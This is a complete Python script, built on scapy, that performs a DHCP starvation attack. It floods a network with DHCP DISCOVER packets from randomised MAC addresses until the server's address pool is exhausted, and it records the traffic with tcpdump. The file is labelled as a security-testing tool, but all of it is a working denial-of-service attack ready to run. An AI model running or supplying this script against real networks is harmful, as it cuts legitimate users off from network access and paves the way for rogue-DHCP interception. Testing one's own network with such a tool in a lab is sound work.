import argparse
import random
import time
import os
from datetime import datetime
import subprocess
import signal

from scapy.all import *

def generate_random_mac():
    return "02:00:00:%02x:%02x:%02x" % (
        random.randint(0, 255),
        random.randint(0, 255),
        random.randint(0, 255),
    )

def send_dhcp_discover(interface):
    dhcp_discover = Ether(src=generate_random_mac(), dst="ff:ff:ff:ff:ff:ff") / \
                    IP(src="0.0.0.0", dst="255.255.255.255") / \
                    UDP(sport=68, dport=67) / \
                    BOOTP(chaddr=[RandString(12, "0123456789abcdef")]) / \
                    DHCP(options=[("message-type", "discover"), "end"])
    
    sendp(dhcp_discover, iface=interface, verbose=0)

def dhcp_starvation(interface):
    while True:
        send_dhcp_discover(interface)
        time.sleep(0.1)  # Add a small delay to avoid overwhelming the network

def start_tcpdump(interface, pcap_filename):
    return subprocess.Popen(["tcpdump", "-i", interface, "-w", pcap_filename])

def stop_tcpdump(tcpdump_process):
    os.kill(tcpdump_process.pid, signal.SIGTERM)

if __name__ == "__main__":
    parser = argparse.ArgumentParser(description="DHCP Starvation Attack Script for Security Testing")
    parser.add_argument("interface", type=str, help="Network interface to use for the attack")

    args = parser.parse_args()

    # Create output directory if it doesn't exist
    output_dir = "./output"
    os.makedirs(output_dir, exist_ok=True)

    # Generate the filename based on the current date and time
    timestamp = datetime.now().strftime("%Y-%m-%d_%H-%M-%S")
    pcap_filename = os.path.join(output_dir, f"DHCP_Starvation_{timestamp}.pcap")

    print(f"Started DHCP Starvation attack, Please refer {pcap_filename} for more information.")

    # Start tcpdump
    tcpdump_process = start_tcpdump(args.interface, pcap_filename)

    try:
        dhcp_starvation(args.interface)
    except KeyboardInterrupt:
        print("Stopping DHCP Starvation attack...")
    finally:
        # Stop tcpdump when the script is interrupted or finishes
        stop_tcpdump(tcpdump_process)
        print(f"DHCP Starvation attack stopped. Capture saved in {pcap_filename}.")


